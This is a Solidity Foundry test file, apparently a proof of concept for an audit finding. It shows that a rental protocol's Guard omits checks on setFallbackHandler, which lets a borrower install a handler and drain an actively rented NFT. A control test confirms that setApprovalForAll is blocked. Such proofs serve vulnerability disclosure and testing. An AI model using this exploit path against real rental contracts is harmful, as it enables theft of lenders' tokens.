// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

import {Guard} from "../src/policies/Guard.sol";
import {Kernel, Keycode} from "@src/Kernel.sol";
import {toKeycode} from "@src/libraries/KernelUtils.sol";
import {Storage} from "@src/modules/Storage.sol";
import {Enum} from "@safe-contracts/common/Enum.sol";
import {
    gnosis_safe_set_fallback_handler_selector,
    shared_set_approval_for_all_selector
} from "@src/libraries/RentalConstants.sol";
import {MockERC721, MockRentalSafe} from "@src/mocks/Mocks.sol";

contract GuardFallbackHandlerTest is Test {
    Kernel internal kernel;
    Storage internal store;
    Guard internal guard;

    MockERC721 internal nft;
    MockRentalSafe internal safe;

    address internal attacker = address(0xA11CE);
    address internal maliciousHandler = address(0xBEEF);
    uint256 internal tokenId = 42;

    function setUp() public {
        kernel = new Kernel();
        store = new Storage();

        // Register the Storage module and wire up the Guard policy.
        kernel.setModuleAddress(toKeycode("STORE"), address(store));
        guard = new Guard(kernel);

        vm.prank(address(kernel));
        guard.configureDependencies();

        // Deploy the collectible and the borrower's rental Safe.
        nft = new MockERC721();
        safe = new MockRentalSafe(nft, tokenId, attacker);

        // The Safe currently holds an actively-rented token.
        nft.mint(address(safe), tokenId);
        store.setRentedOut(address(safe), address(nft), tokenId, true);
    }

    /**
     * Proof: the vulnerable Guard performs no validation on `setFallbackHandler`,
     * so a borrower can install an arbitrary fallback handler on their rental
     * Safe and use it to drain an actively-rented ERC721. We assert on the final
     * ownership of the token, the state the exploit corrupts.
     */
    function test_proof_borrowerHijacksRentedToken() public {
        // Borrower installs their own fallback handler (Guard fails to block it).
        safe.installFallbackHandler(guard, maliciousHandler);

        // The installed handler lets the borrower pull the rented token out.
        safe.drainViaFallbackHandler();

        // The rented token is now owned by the borrower.
        assertEq(nft.ownerOf(tokenId), attacker);
    }

    /**
     * Control: the Guard DOES block `setApprovalForAll` on both the vulnerable
     * and fixed code. This shows the Guard's selector-screening machinery works
     * for the selectors it knows about, and that `setFallbackHandler` slipping
     * through is a genuine omission rather than a non-functional Guard.
     */
    function test_guardBlocksSetApprovalForAll() public {
        bytes memory data = abi.encodeWithSelector(
            shared_set_approval_for_all_selector,
            address(nft),
            true
        );

        vm.prank(address(safe));
        vm.expectRevert();
        guard.checkTransaction(
            address(nft),
            0,
            data,
            Enum.Operation.Call,
            0,
            0,
            0,
            address(0),
            payable(address(0)),
            "",
            address(0)
        );
    }
}
